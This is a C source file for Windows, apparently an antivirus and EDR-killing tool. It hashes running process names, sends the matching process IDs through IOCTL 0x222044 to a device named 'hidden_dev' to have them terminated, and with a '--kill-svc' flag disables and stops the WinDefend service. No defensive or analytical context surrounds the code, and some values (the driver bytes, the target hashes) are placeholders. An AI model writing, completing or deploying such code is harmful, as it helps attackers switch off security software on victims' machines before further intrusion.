#include <windows.h>
#include <tlhelp32.h>
#include <stdint.h>
#include <string.h>

#define KSL_IOCTL_TERMINATE 0x222044
#define FNV_OFFSET_64 0xcbf29ce484222325ULL
#define FNV_PRIME_64  0x100000001b3ULL

static const uint8_t enc_driver[] = { 0x1a, 0x2b, 0x3c, 0x4d };
static const uint64_t target_hashes[] = { 0x1122334455667788ULL, 0x99aabbccddeeff00ULL };

static uint64_t fnv1a_lower(const wchar_t *s) {
    uint64_t h = FNV_OFFSET_64;
    while (*s) {
        wchar_t c = (*s >= L'A' && *s <= L'Z') ? (*s + 32) : *s;
        h ^= (uint8_t)(c & 0xff);
        h *= FNV_PRIME_64;
        s++;
    }
    return h;
}

static void disable_and_stop_svc(SC_HANDLE scm, const wchar_t *name) {
    SC_HANDLE svc = OpenServiceW(scm, name, SERVICE_CHANGE_CONFIG | SERVICE_STOP);
    if (svc) {
        ChangeServiceConfigW(svc, SERVICE_NO_CHANGE, SERVICE_DISABLED, SERVICE_NO_CHANGE, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
        SERVICE_STATUS st;
        ControlService(svc, SERVICE_CONTROL_STOP, &st);
        CloseServiceHandle(svc);
    }
}

int main(int argc, char **argv) {
    int kill_svc = (argc > 1 && strcmp(argv[1], "--kill-svc") == 0);
    HANDLE hDev = CreateFileW(L"\\\\.\\hidden_dev", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            uint64_t h = fnv1a_lower(pe.szExeFile);
            if (h == target_hashes[0] || h == target_hashes[1]) {
                uint8_t buf[8];
                *(DWORD *)buf = 8;
                *(DWORD *)(buf + 4) = pe.th32ProcessID;
                DWORD ret = 0;
                DeviceIoControl(hDev, 0x222044, buf, 8, NULL, 0, &ret, NULL);
            }
        } while (Process32NextW(snap, &pe));
    }
    if (kill_svc) {
        SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
        if (scm) {
            disable_and_stop_svc(scm, L"WinDefend");
            CloseServiceHandle(scm);
        }
    }
    return 0;
}
